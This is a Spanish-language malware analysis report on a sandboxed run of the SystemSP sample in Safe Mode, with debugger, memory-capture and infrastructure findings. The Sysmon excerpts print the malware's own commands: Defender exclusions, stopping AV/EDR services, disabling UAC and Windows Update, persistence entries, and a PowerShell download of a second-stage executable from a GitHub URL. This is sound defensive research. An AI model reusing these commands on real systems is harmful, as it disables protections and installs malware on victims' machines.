# F27 — SystemSP en Safe Mode: ciclo completo, causa raíz del bloqueo y captura de memoria

Fecha: 2026-12-17/18
Estado: **F27 completado con éxito analítico**. La extracción y ejecución real de SystemSP en Safe Mode quedaron confirmadas por Sysmon; además se capturó un core de memoria de Safe Mode en una recaptura instrumental con el reboot final congelado.

## 1. Resultado ejecutivo

F27 resolvió el bloqueo que impedía lanzar TREZ bajo e3dbg y produjo tres resultados centrales del proyecto:

1. **Telemetría completa del ciclo real**: Sysmon registró staging, descarga del RAR, entrada en Safe Mode, extracción de SystemSP, ejecución de `max.vbs`/`babuchen.bat` y retorno a modo normal.
2. **Trazabilidad e3dbg completa de TREZ**: `e3dbg-f27.jsonl` recorre la cadena de staging, scan, comprobaciones TXT, archive/dropbox, endgame, fetch y response handling.
3. **Primera memoria de SystemSP activo en Safe Mode con extracción desbloqueada**: el core `f27-safemode-recapture.core` contiene procesos `cmd.exe` ejecutando `babuchen.bat` y procesos `timeout.exe /t 3600` que mantenían congelado el reboot final.

La VM siguió sin NICs durante todo el trabajo (`nic1..8=none`). La red del malware quedó confinada a la infraestructura falsa en loopback.

## 2. Causa raíz del bloqueo inicial de e3dbg

El bloqueo no era el wrapper, ni la consola interactiva, ni el tamaño de TREZ. Era una dependencia de runtime ausente.

### Síntoma

`e3dbg.exe` aparecía como proceso vivo, pero:

- nunca creaba `C:\tools\e3dbg-f27.jsonl`;
- nunca spawneaba `TREZ_nearorig.exe`;
- consumía 0 CPU y quedaba en espera dentro del loader de Windows.

### Evidencia

En la línea temporal F26, cuando e3dbg sí funcionó, Sysmon mostraba la carga de:

```text
C:\tools\vcruntime140.dll
```

En F27 ese DLL no existía ni en `C:\tools` ni en `System32`. La preparación había copiado los vcruntimes únicamente a `C:\Program Files\WinRAR\`, no junto a e3dbg.

### Corrección validada

Se copiaron dentro del guest desde `C:\Program Files\WinRAR\` a `C:\tools\`:

- `vcruntime140.dll`
- `vcruntime140_1.dll`

Tras eliminar el e3dbg atascado, una prueba benigna contra `cmd.exe` creó jsonl, spawn y breakpoints. Solo después se lanzó TREZ real.

**Requisito permanente para futuros preps**: `e3dbg.exe` necesita los vcruntimes side-by-side en `C:\tools` o instalados en el sistema. El prep debe hacer una aserción GO/NO-GO de esos DLL, no solo de TREZ/e3dbg.

## 3. Ciclo pristine F27 confirmado por Sysmon e infra

Los tiempos siguientes son los timestamps Sysmon salvo cuando se indique record ID. En Safe Mode el reloj guest retrocedió, así que el orden correcto debe inferirse por `record` EVTX, no por orden lexicográfico del timestamp.

### 3.1 Staging en modo normal

```text
rec=421391 21:30:28 e3dbg.exe lanzado
rec=421938 21:31:00 TREZ_nearorig.exe PID 2556 creado por e3dbg
rec=422811 21:31:02 cmd /C tasklist /FO CSV /NH
rec=423690 21:31:05 TREZ escribe C:\ProgramData\archive.rar
rec=423693 21:31:05 TREZ escribe C:\ProgramData\dlldll.vbs
rec=423720 21:31:05 TREZ escribe C:\ProgramData\dlldll.bat
rec=423752 21:31:05 TREZ escribe C:\ProgramData\TXT1
rec=423745 21:31:05 wscript //B C:\ProgramData\dlldll.vbs
rec=423995 21:31:08 cmd.exe /c C:\ProgramData\dlldll.bat
rec=424844 21:31:18 UserInit reescrito para incluir dlldll.vbs
rec=425055 21:31:20 bcdedit /set {default} safeboot minimal
rec=425235 21:31:21 shutdown /r /t 300
```

La infraestructura falsa confirma la ruta real de obtención:

```text
21:31:04 GET pastebin.com/raw/E3s5iTTz/ -> 200, 114 bytes, label systemsp-paste
21:31:05 GET www.dropbox.com/.../SystemSP.rar?...&dl=1 -> 200, 4014 bytes, label systemsp-rar
```

`archive.rar` recuperado tiene SHA256 `A50E078598A08FAA5EC554C36E58CF201F167E5F272B39F5107FFFC6C44369F8`, idéntico al original servido y al artefacto F26.

### 3.2 Entrada en Safe Mode y extracción real

En el boot seguro, los timestamps Sysmon retroceden a aproximadamente `21:17-21:18` aunque sus record IDs son posteriores al staging. Esta es una anomalía de reloj/timesync del guest, no un viaje atrás real de la ejecución.

```text
rec=487932 userinit.exe
rec=488007 wscript.exe "C:\ProgramData\dlldll.vbs"
rec=488680 cmd.exe /c C:\ProgramData\dlldll.bat
rec=488964 sc query Themes                       -> rama Safe Mode
rec=489550 UnRAR.exe crea C:\ProgramData\SystemSP
rec=489551 UnRAR.exe crea C:\ProgramData\SystemSP\SystemSP
rec=489555 UnRAR.exe crea max.vbs
rec=489556 UnRAR.exe crea babuchen.bat
rec=489557 UnRAR.exe crea rodendron.vbs
rec=489558 UnRAR.exe crea WinStatChecking.bat
rec=490993 wscript.exe ...\max.vbs
rec=491236 wscript.exe ...\max.vbs /elevate
rec=491725 powershell Add-MpPreference exclusiones amplias
```

Esto responde afirmativamente a la pregunta abierta de F27: **SystemSP sí se extrajo y sí empezó a ejecutarse durante Safe Mode**.

### 3.3 `babuchen.bat` en Safe Mode

`max.vbs` lanzó `babuchen.bat`:

```text
rec=499592 cmd.exe /c C:\ProgramData\SystemSP\SystemSP\babuchen.bat
rec=499804 reg add EnableLUA=0
rec=499876-500599 net stop contra servicios AV/EDR habituales
rec=500640-500693 reg delete wuauserv/UsoSvc/BITS/WaaSMedicSvc
rec=500710-500726 políticas para desactivar Windows Update
rec=500743-500785 borrado de tareas Windows Update/UpdateOrchestrator
rec=500802 reagentc /setreimage /path ""
rec=500957 RunOnceEx\0001\RodendronLoader -> rodendron.vbs
rec=500978 powershell Set-MpPreference -UILockdown $true
rec=501476 bcdedit /deletevalue {current} safeboot
rec=501512 creación de C:\ProgramData\TXT2
rec=501513 shutdown /r /t 5 /f
```

La ventana de ejecución en Safe Mode fue suficiente para la extracción y la fase anti-defensa inicial, pero el reboot final llegó muy pronto para capturar memoria de forma fiable con un offset fijo.

### 3.4 Continuación tras volver a modo normal

En el boot posterior, `RunOnceEx` activó `rodendron.vbs`:

```text
rec=541140 userinit.exe
rec=541197 wscript.exe dlldll.vbs
rec=541202 wscript.exe max.vbs          -> salen rápido porque TXT2 ya existe
rec=543858 rodendron.vbs desde rundll32 iernonce.dll,RunOnceExProcess
rec=544586 rodendron.vbs /elevated
rec=545401 powershell Invoke-WebRequest https://github.com/boycots563/wlt56/raw/main/Windows%20Compatibility%20Agent.exe
rec=582719 schtasks /create /tn "Runtime Management Agent" /tr "wscript.exe C:\ProgramData\WinDate32\WinMainTELE.vbs" /sc onlogon /delay 0002:00 /rl highest
rec=582910 WinStatChecking.bat
rec=583423 netsh interface show interface | find "Connected"
rec=584844 ipconfig /flushdns
```

Hallazgo importante: **el intento de descarga GitHub no queda demostrado como éxito**. Sysmon no registra creación de `Windows Compatibility Agent.exe` ni ficheros bajo `WinDate32`, y `infra_hits.log` no contiene hit HTTP para GitHub. Lo observable es el intento y la persistencia planificada por `rodendron`, no la entrega del segundo stage. La infra falsa actual parece insuficiente para emular GitHub/HTTPS en esta rama.

## 4. Cobertura Sysmon y anomalía de reloj

Artefacto principal:

- `collect-manual\f27-sysmon.evtx`
- tamaño: 528.551.936 bytes
- SHA256: `E625B15F9DA4B7ABD4EB971C21F6A2F6F603BB4A6499484F2CB027076123106E`
- registros totales parseados: 369.956
- registros seleccionados en timeline: 161.485
- ventana de timestamps: `2026-12-17T20:42:06Z` a `2026-12-17T21:49:07Z`

La ventana de Safe Mode presenta timestamps regresivos: eventos posteriores por record ID aparecen como `21:17-21:18`, anteriores numéricamente al staging de `21:31`, y el boot normal posterior vuelve a `21:43+`. Por tanto:

- **no ordenar la narrativa por timestamp dentro de esta ventana**;
- usar `record` EVTX como orden causal;
- correlacionar con screenshots/host monitor cuando se necesite tiempo real.

## 5. e3dbg

`collect-manual\e3dbg-f27.jsonl`:

- tamaño: 34.497 bytes
- SHA256: `48619D0D2A748209A3AA9131B9E0CFD83424EEA831493C2A41D43B3C13B966AF`
- contiene 118 eventos jsonl y cubre las cadenas principales:
  - `main_orchestrator`
  - staging completo
  - scan/tasklist
  - `txt_checks_start`
  - archive chain
  - dropbox chain
  - endgame chain
  - fetch/executor/response chain
- finaliza por timeout pasivo del depurador tras ~90 s, no por fallo del staging.

Limitación observada: la captura `exec_text` en `fetch_return_tail` produjo padding `\xee` en vez del texto esperado. La heurística de dereferencia de memoria ejecutable misfireó en ese punto y debe tratarse como no fiable en este run.

## 6. Captura de memoria

### 6.1 El primer core automático no es válido como Safe Mode

`f27-safemode.core` fue producido por el monitor original en `t_reboot+260s`. Los screenshots posteriores demuestran que ese offset llegó tarde:

- `t+162`: escritorio Safe Mode estable
- `t+183`: aviso de shutdown de `babuchen`
- `t+203`: ya reiniciando
- `t+223/243`: boot posterior/normal
- core iniciado en `t+260`

Por tanto, ese fichero debe tratarse como **core post-Safe Mode / normal boot**, no como evidencia de memoria de Safe Mode. Se conserva solo como artefacto de depuración del harness salvo que se decida borrarlo explícitamente por espacio.

### 6.2 Recaptura instrumental correcta

La recaptura sí validada es instrumental, no pristine:

1. Se reutilizó el estado ya desplegado de SystemSP.
2. Se borraron `TXT1` y `TXT2` para reactivar la cadena.
3. Se sustituyó el `shutdown /r /t 5 /f` final de `babuchen.bat` por `timeout /t 3600 /nobreak` en una copia de harness.
4. Como `dlldll.bat` re-extrae `archive.rar` y sobrescribía el patch, se modificó `dlldll.bat` para copiar el `babuchen` congelado **después de la extracción y antes de lanzar `max.vbs`**.
5. Se fijó de nuevo `safeboot minimal` y se reinició.
6. La captura se hizo por detección visual de Safe Mode, no por offset fijo.
7. Antes de pausar se validó que la pantalla seguía siendo escritorio Safe Mode estable.

Log de captura:

```text
23:27:37 SAFEMODE-DESKTOP-DETECTED t+82s
23:28:07 pre-pause-still-safe=True
23:28:07 pause rc=0
23:29:24 core-dump rc=0 elapsed=77s size=8730319180
23:29:24 resume rc=0
```

Artefactos:

| artefacto | tamaño | SHA256 |
|---|---:|---|
| `f27-safemode-recapture.core` | 8.730.319.180 | `7EA426B9BC4975253D08638214EA5353853F03293816D9E75258FC0B4F13D255` |
| `f27-safemode-recapture.rawmem` | 9.126.805.504 | `B968456AC6BBD933370AED7843EFEA8504C57E183FDF9BBB2D9D2ECFADEB432C` |

### 6.3 Qué contiene la memoria

Volatility 3 identifica Windows 10 19041 x64, 2 vCPU, `SystemTime=2026-12-17 22:09:24+00:00`.

Procesos clave en `windows.pslist`/`windows.cmdline`:

```text
sysmon64.exe PID 1264/1816     activo desde el boot seguro
userinit.exe PID 1980          22:08:39, terminó 22:09:08
explorer.exe PID 2028          activo
cmd.exe PID 2012               "C:\Windows\System32\cmd.exe" /c ""C:\ProgramData\SystemSP\SystemSP\babuchen.bat"
cmd.exe PID 1556               mismo comando babuchen.bat
timeout.exe PID 2524           timeout /t 3600 /nobreak
timeout.exe PID 2292           timeout /t 3600 /nobreak
```

Es decir: el core contiene **la fase final de `babuchen` congelada en memoria** justo donde el malware habría reiniciado normalmente. La duplicidad de dos cadenas `cmd+babuchen+timeout` se atribuye a la reactivación sobre un estado ya contaminado/instrumentado, no debe interpretarse como comportamiento pristine duplicado.

## 6.4 Addendum posterior: segunda etapa WinDate32 recuperada estáticamente

Después de cerrar el ciclo F27, la brecha `WinMainTELE.vbs`/`Windows Compatibility Agent.exe` se redujo sustancialmente por análisis estático del `appy.exe` Rust ya preservado: contiene embebido el PowerShell completo de `C:\ProgramData\WinDate32\script.ps1` y las cadenas necesarias para materializar `WinMainTELE.vbs`. El addendum completo está en `reports/analysis/APPY-WINDATE32-STATIC-20261217.md`.

Consecuencia para interpretar F27: la descarga de `Windows Compatibility Agent.exe` no se materializó en la corrida, pero la cadena posterior ya no es desconocida. F27 sigue siendo evidencia de intento/persistencia anticipada; la capacidad concreta del cliente PowerShell queda probada estáticamente por el artefacto embebido.

## 7. Lecciones operativas nuevas

1. **vcruntime side-by-side**: e3dbg puede parecer vivo sin llegar jamás a `main()` si faltan `vcruntime140*.dll`; no habrá jsonl ni spawn.
2. **PowerShell y bcdedit**: `{default}` debe ir citado (`'{default}'`) en PowerShell; si no, se interpreta como scriptblock y el comando falla. La verificación debe ser case-insensitive (`safeboot Minimal`).
3. **El archive sobrescribe patches**: no basta parchear `babuchen.bat` en disco; `dlldll.bat` extrae de nuevo el RAR y restaura el original. Hay que parchear después de la extracción, repacar el RAR o insertar una copia post-extract en `dlldll.bat`.
4. **Captura visual robusta**: un solo screenshot positivo no basta; hay que revalidar inmediatamente antes de `pause`/`dumpvmcore`. La primera recaptura falló porque el malware reinició durante el settle.
5. **`dumpvmcore` funciona con la VM pausada**; pausar es preferible a dejar correr una ventana de segundos.
6. **guestcontrol sigue siendo frágil**: procesos `cmd.exe` huérfanos o sesiones en estado `starting` bloquean nuevas sesiones. Reiniciar `VBoxService` dentro del guest recupera el canal. Evitar sondas concurrentes.
7. **Safe Mode no tiene guestcontrol**; toda la observación crítica debe ser host-side por screenshots/pixels.
8. **No usar timestamps Sysmon como orden causal en esta ventana**; usar record IDs.
9. **La barrera GitHub no era solo contenido/ruta**: la infra ya contenía certificado y payload, pero el guest no confiaba en `fakenet-static-ca` y el binario desplegado no tenía logging `TLS-HANDSHAKE-FAIL`. Una corrida F28 debe instalar la CA en Trusted Root y usar el servidor con logging TLS.

## 8. Inventario de evidencia principal

| artefacto | SHA256 / nota |
|---|---|
| `collect-manual\f27-sysmon.evtx` | `E625B15F9DA4B7ABD4EB971C21F6A2F6F603BB4A6499484F2CB027076123106E` |
| `collect-manual\e3dbg-f27.jsonl` | `48619D0D2A748209A3AA9131B9E0CFD83424EEA831493C2A41D43B3C13B966AF` |
| `collect-manual\infra_hits.log` | `2C3D49790B77CCE805E8D561E83960BC915D350D74A37AC5FDF54B3795E891FE` |
| `collect-manual\archive.rar` | `A50E078598A08FAA5EC554C36E58CF201F167E5F272B39F5107FFFC6C44369F8` |
| `collect-manual\dlldll.bat` | `7FCC04FE04BC23D23D3A36BAF744E028C5CD7DCEDF4EA08905C80AC6BD85EB8D` |
| `collect-manual\dlldll.vbs` | `33A4B1806A4F05E0E19633113B0ACE5DD4B63F39E8E39E6E2EF18A2C64FADCD0` |
| `SystemSP\babuchen.bat` | `E861568C8C88B45ED8F969E31DA8FBF0CC6CC4A8466E255EF21C446178463875` |
| `SystemSP\max.vbs` | `4EDBC0F24B9C11875BCBC9DFC628DD47C3F9EEA9807750487602D00CDAC15707` |
| `SystemSP\rodendron.vbs` | `493B1137F016C03F7D0037FA5E190A01ACA7DCD05074D36518499B98F706BED4` |
| `SystemSP\WinStatChecking.bat` | `ACE44B9955E119A36C6F63ECD6F3F4B5F6F052EEED83BF93FB96B508E9E938F8` |
| `f27-safemode-recapture.core` | `7EA426B9BC4975253D08638214EA5353853F03293816D9E75258FC0B4F13D255` |
| `f27-safemode-recapture.rawmem` | `B968456AC6BBD933370AED7843EFEA8504C57E183FDF9BBB2D9D2ECFADEB432C` |

Análisis generados:

- `analysis-sysmon\sysmon-processes.csv`
- `analysis-sysmon\sysmon-files.csv`
- `analysis-sysmon\sysmon-registry.csv`
- `analysis-sysmon\sysmon-network.csv`
- `analysis-sysmon\sysmon-timeline.jsonl`
- `analysis-sysmon\sysmon-key-events.txt`
- `f27-vol-windows-info.txt`
- `f27-vol-pslist.txt`
- `f27-vol-psscan.txt`
- `f27-vol-cmdline.txt`
- `f27_capture_only.py` y `f27-capture-only.log`

## 9. Próximos pasos recomendados

1. **Análisis profundo del core**: extraer memoria de los `cmd.exe`/`timeout.exe`, inspeccionar handles, environment blocks, comandos en memoria y restos de `wscript`/PowerShell.
2. **Harness permanente**: promover `gc.py` y la lógica de `f27_capture_only.py` a `scripts/dynamic/`, con detección de Safe Mode por píxeles, revalidación pre-pausa y freeze post-extract integrado.
3. **Segunda etapa WinDate32**: ya recuperada estáticamente en `APPY-WINDATE32-STATIC-20261217.md`; una corrida F28 dinámica es opcional y debería centrarse en validar la transición WCA→appy/WinDate32 instalando la CA fake en Trusted Root y usando logging TLS.
4. **Decidir el primer core mistimed**: conservar como depuración o borrarlo explícitamente; ocupa ~8,7 GB y no es evidencia válida de Safe Mode.
5. **Commit consolidado F22-F27** separando código/reportes de artefactos grandes.
6. Reanudar P3-017 y P3-018 cuando el commit/documentación queden estabilizados.
